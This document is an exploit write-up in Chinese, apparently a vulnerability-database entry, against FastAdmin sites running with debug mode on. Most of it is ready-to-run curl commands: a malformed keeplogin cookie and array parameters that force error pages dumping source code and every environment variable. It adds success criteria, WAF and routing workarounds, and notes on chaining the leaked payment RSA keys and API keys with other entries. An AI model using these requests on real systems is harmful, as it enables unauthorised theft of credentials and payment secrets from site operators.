# FastAdmin 随机后台入口 + 畸形 keeplogin cookie → app_debug 业务层源码/环境变量泄露

与 id 628（数组参数 / file[] 上传 / 免登录白名单动作）和 id 817（api/user 空指针）同根因（app_debug=true），
本条是**第四种触发面**：从后台模块的 autologin() 打进业务层，可白盒 application/admin/** 下的任意业务文件，
而不是只能看框架源码（ThinkPHP 的 Request::typeCast 只影响参数，不影响这里的 Cookie 解析）。

## 前置
- 目标为 FastAdmin（ThinkPHP 5.0.x），app_debug=on
  （判断：任意非法路由 / 数组参数是否返回 System Error 源码页）
- 后台入口是随机文件名（FastAdmin 安装时改名，默认 admin.php），需要先定位，来源可以是：
  * 已泄露的 fa_admin_log / 访问日志 / 前端 JS / 目录枚举（admin.php 或 <随机名>.php）
  * 登录页返回 <title>登录</title> 即可确认
- 无需任何账号/凭据

## 1) 确认入口是 FastAdmin 登录页
curl -sk --noproxy '*' -D - 'https://<TARGET>/<ADMIN_ENTRY>.php/index/login' -o login.html
# 判据：200 + <title>登录</title>（6KB 级）+ Set-Cookie: PHPSESSID=...
# 404 说明入口名不对，换候选

## 2) （核心）畸形 keeplogin cookie → Auth.php autologin() 越界
# 关键：FastAdmin 用 explode('|', $keeplogin) 取 4 段；把分隔符换成 %09(TAB)，
#       explode('|') 只返回 1 个元素，list($id,$keeptime,$expiretime,$key) 取下标 1 → ErrorException
curl -sk --noproxy '*' --http1.1 -D - \
  -H 'X-Forwarded-For: 127.0.0.1' \
  -H 'Cookie: keeplogin=1%0986400%091794415895%0985fc88f74d9808d14dd35266fa49aaaa' \
  'https://<TARGET>/<ADMIN_ENTRY>.php/index/login?url=%2F<ADMIN_ENTRY>.php%2Findex%2Findex' \
  -o dbg.html
# 判据（三条同时成立）：
#   HTTP/1.1 500 + <title>System Error</title>（60-70KB）
#   正文含 "[8] ErrorException in Auth.php line <N>" 与 "未定义数组下标: 1"
#   Source Code 窗显示 application/admin/library/Auth.php 的 autologin()
#   同页 Environment Variables 明文列出全部 env（支付 RSA 私钥 / 第三方 API Key / 内网 IP / 绝对路径）
# 阴性对照：不带畸形 cookie 时同路由 → 200 登录页，无异常

## 3) 同一根因扩面：admin 模块任何数组参数
curl -sk --noproxy '*' --http1.1 \
  'https://<TARGET>/<ADMIN_ENTRY>.php/ajax/lang?controllername[]=x&actionname=login&lang=zh-cn'
# 判据：500 + Call Stack 出现 input() in Ajax.php / Ajax->lang()，同样 dump 全量 env

## 失败时的常见原因
- app_debug=off：500 但只有 "系统发生错误"/JSON，无源码无 env → 本条不成立
- PHP 8：list() 越界可能抛 ValueError 而非 ErrorException，页面文案不同，仍可能出源码
- keeplogin 被前置 WAF 丢弃，或 %09 被二次编码成 %2509
- 后台入口改名不同：FastAdmin 入口文件在 require thinkphp 前后有固定结构，可先探 /<entry>.php/index/index
- 站点前置 nginx 按 Host 选路：直连 IP 时必须带正确 Host/SNI，否则打到默认 vhost 造成假阴性

## 影响
env 中常同时出现支付通道商户 RSA 私钥、第三方支付/链上 API Key、内网 IP 与部署绝对路径，
可与同库 id 726（易宝 YOP 余额查询）、id 662（AVATA 链上资产）直接串联验活。